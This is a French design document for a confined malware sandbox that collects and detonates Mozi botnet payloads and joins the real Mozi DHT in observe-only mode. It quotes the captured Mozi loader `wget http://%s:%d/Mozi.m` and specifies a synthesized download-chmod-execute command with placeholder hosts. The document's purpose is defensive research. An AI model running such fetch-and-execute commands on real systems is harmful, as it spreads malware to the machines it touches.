<!--
  SPDX-License-Identifier: LicenseRef-CMSD-1.0
  Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
  Source-Disclosed License — All rights reserved except as expressly granted.
  See LICENCE-CMSD-1.0.md for terms.
-->

# Collecte systématique des charges + adhésion réelle à la DHT Mozi — conception

Écrit pour : le propriétaire. Décisions prises (ci-dessous), construction après l'atterrissage de
l'agent sas-banc en cours.

## Constat (terrain gk6, 13/12)

- Bandeau pensionnaire : « 0 charge(s) collectée(s) · 14 non collectée(s) · 2 ordres de
  téléchargement relevés, non exécutés ». `relais-autorise.json` = `{"urls": []}`, relais Tor inactif.
- Cause 1 : les chargeurs sont des GABARITS (`wget http://%s:%d/Mozi.m`, injection NewNTPServer) ;
  l'hôte réel est rempli à l'exécution par le pair C2/DHT, absent de la commande captée →
  `urls_de_session` n'extrait rien → liste vide → rien de collecté.
- Cause 2 : la collecte n'a lieu que si le relais Tor est armé ; sur le pensionnaire il est éteint.
- Cause 3 (le fond) : le clone armé parle à NOTRE répondeur DHT privé (bac fermé V4), donc aucun
  VRAI ordre n'arrive. Le collecteur d'ordres DHT (v1) décode, mais rien à décoder.

## Décisions

1. **Collecte TOUJOURS, exécution séparée.** À l'armement d'un pensionnaire, les charges/scripts/
   fichiers proposés sont COLLECTÉS systématiquement pour analyse et rapport. L'EXÉCUTION
   (détonation/enchaînement dans un clone d'appareil) reste un geste distinct, sur demande.
2. **Adhésion réelle à la DHT en UDP direct depuis gk6** (arbitrage du propriétaire 13/12) : Tor ne
   transporte pas l'UDP ; le clone armé rejoint la vraie DHT Mozi en UDP direct depuis gk6 (le banc,
   jamais gk2). Le botnet voit l'IP de gk6. OBSERVE + COLLECTE seulement.

## Partie A — Collecte systématique des charges

### Ce qui se construit (sas-banc)
- **Résolution du gabarit** : quand un ordre de téléchargement a un hôte-gabarit (`%s`, `%d`,
  placeholder), résoudre l'hôte:port depuis le CONTEXTE C2 — la destination que le clone a
  réellement contactée pour ce dialogue, ou la source de l'ordre DHT capté (collecteur v1). Ajouter
  l'URL résolue à `relais-autorise.json` (schéma, hôte, port, nom).
- **Collecte automatique** : pour un pensionnaire armé, le relais passe en mode COLLECTE —
  chaque chargeur autorisé est tiré par Tor (TCP), rangé dans le magasin de charges du passage
  (`charges/<sha256>.zip`), SHA-256 calculé, puis analysé (famille, YARA, chaîne) et porté au
  rapport. TOUJOURS, sans détoner.
- **Frontière** : sortie des chargeurs TCP par Tor uniquement (jamais l'IP du banc pour les
  chargeurs) ; gk6 uniquement ; stocké, jamais exécuté. Quota `ChargesMax`, bornes inchangées.
  Une ligne d'audit par charge collectée.
- **Exécution** : inchangée et distincte — le pont Vivarium→DeviceLab détone la session+charges
  dans le modèle choisi, sur demande.

## Partie B — Adhésion réelle à la DHT (UDP direct gk6)

### Ce qui se construit (puits, Go)
- **Sortie DHT UDP directe** quand le pensionnaire est armé en mode adhésion : les requêtes KRPC du
  clone (ping/find_node/get_peers/announce_peer) sont relayées en UDP vers les nœuds d'amorçage et
  pairs RÉELS (dht.transmissionbt.com, routeurs BT publics) ; les réponses reviennent au clone. Le
  décodeur de config (collecteur v1) décode alors les VRAIS ordres, qui déclenchent la collecte
  (Partie A).
- **Frontière de confinement (non négociable)** :
  - gk6 UNIQUEMENT (marqueur `/etc/secubox/devicelab/banc`), jamais gk2.
  - OBSERVE + REÇOIT seulement : on ne RÉPUBLIE jamais la config vers d'autres pairs, on ne répond
    pas aux requêtes d'autrui avec des données réelles (pas d'amplification, pas de nœud bot
    fonctionnel), on n'exécute aucun ordre, on ne relaie aucune attaque.
  - Démarre en OBSERVATION, activable par geste administrateur explicite, par passage.
  - UDP sortant borné (débit, nombre de pairs, durée = vie du clone) ; une ligne d'audit à
    l'adhésion et par ordre reçu ; adresses masquées à l'affichage.
  - L'IP de gk6 est exposée à la DHT : assumé (banc), documenté.

### Approche rejetée
- Tunnel UDP anonymisant (WireGuard/VPN) : écarté par le propriétaire pour l'instant (UDP direct
  gk6 retenu) ; réévaluable si l'exposition d'IP pose problème.

## Partie C — Console de détonation sur la device map (demande propriétaire 13/12)

La page DeviceLab (« device map ») devient la CONSOLE : le collecteur y est visible, et l'opérateur
détone à la main pour voir ce qui se passe.

### Ce qui se construit (devicelab)
- **Collecteur visible** : lister les charges/fichiers collectés (nom, SHA-256, taille, famille,
  passage/origine), lecture depuis le magasin de charges — adresses masquées.
- **Geste « faire péter »** : on CHOISIT un device (modèle, p.ex. le MIPS OpenWrt ou le telnet ARM),
  on CHOISIT une charge collectée, et on lance un passage de détonation de CETTE charge dans un clone
  de CE modèle. Résultat rendu : chaîne d'attaque, processus lancés, fichiers posés, contacts
  tentés (gardés au puits), niveaux — « ce qui se passe ».
- **Endpoint** : `POST /detoner {modele, charge}` (require_jwt, X-SBX-Geste) — place la charge dans
  le catalogue du clone du modèle choisi et lance le passage ; l'API ne lance rien elle-même (verbe
  root, comme /passer). Confinement inchangé : gk6, clone LXC jetable, C2 au puits, sortie Tor.
- **Frontière** : l'exécution reste le geste EXPLICITE (jamais automatique) ; la collecte (Partie A)
  reste, elle, systématique.

### Mécanisme concret (rétro-ingénierie du chemin existant, 13/12)

Rien de neuf côté exécution : on réutilise le chemin `passer_rejeu` + `_tirer_catalogue` (#4655), déjà
confiné et relu. Une détonation = un passage de rejeu dont la session synthétisée fait TÉLÉCHARGER puis
EXÉCUTER la charge choisie.
- **Résolution SHA → origine** (côté devicelab, verbe root, JAMAIS exposée à l'UI) : la charge est
  `charge` = son `sha256` (ce que liste `GET /charges`). Le ctl root retrouve le passage du banc qui
  porte `charges/<sha>.zip`, lit son `flux.jsonl` pour la ligne `verdict:"relaye"` correspondante et en
  tire `(hôte, port, nom)`. L'IP reste côté root ; l'UI ne voit que le sha et le nom masqué.
- **Session synthétisée** : une session `.jsonl` d'une commande chargeur
  `wget http://<hôte>:<port>/…/<nom> ; chmod +x <nom> ; ./<nom>`. `_charges_de_session` l'extrait,
  `_tirer_catalogue` appelle `catalogue-tirer ID HÔTE PORT NOM` (déjà existant : copie la charge
  relayée du banc, même hôte/port/nom/taille, dans `passages/<ID>/catalogue/<nom>`), et le puits la
  sert HORS LIGNE au clone. Le clone détone ; `_duree_observation` tient la vie du clone pour la suite
  de la chaîne. Mode de rapport dédié `detonation` (miroir de `rejeu_simule`).
- **Garde-fous** : gk6 uniquement (marqueur `/etc/secubox/devicelab/banc`, déjà vérifié par les autres
  verbes) ; `charge_ok`/`id_ok`/`hote_ok`/`port_ok` revalidés ; un seul passage à la fois (verrou
  d'armement) ; une ligne d'audit root au dépôt et à la détonation (sha, modèle), adresses masquées.
- **Boucle locale** : relais Tor ÉTEINT pour ce passage (le puits répond localement, cf. ci-dessous) ;
  aucune sortie Internet n'est nécessaire à la détonation (la charge vient du catalogue du banc).

### Boucle LOCALE par défaut (arbitrage 13/12)
La détonation tourne en BOUCLE LOCALE FERMÉE : le puits répond localement au C2 ET à la DHT du clone
(simulateur + répondeur DHT privé V4 déjà en place). Le bot détoné est donc ACTIF et RÉPOND, déroule
sa chaîne, et on observe « ce qui se passe » — SANS aucune sortie Internet, sans la vraie DHT. C'est
le défaut, le plus sûr. L'adhésion à la vraie DHT (Partie B) est un mode SÉPARÉ, réservé à la
collecte de VRAIS ordres entrants ; la détonation n'en a pas besoin.

## Ordre de construction
1. Exposer `modele` dans `pensionnaire/vivant` (débloque le badge de la device map, devicelab 0.8.0).
2. Partie A (collecte systématique).
3. Partie C (console de détonation : collecteur visible + geste « faire péter » device × charge).
4. Partie B (adhésion DHT UDP directe), en observation, relecture sécurité avant activation.

## Hors périmètre
- Vérification ECDSA des ordres (v2 du collecteur, specs 2026-12-13-mozi-ordres-dht).
- Validation d'un passage réel sur le modèle MIPS OpenWrt (rootfs posé sur gk6).
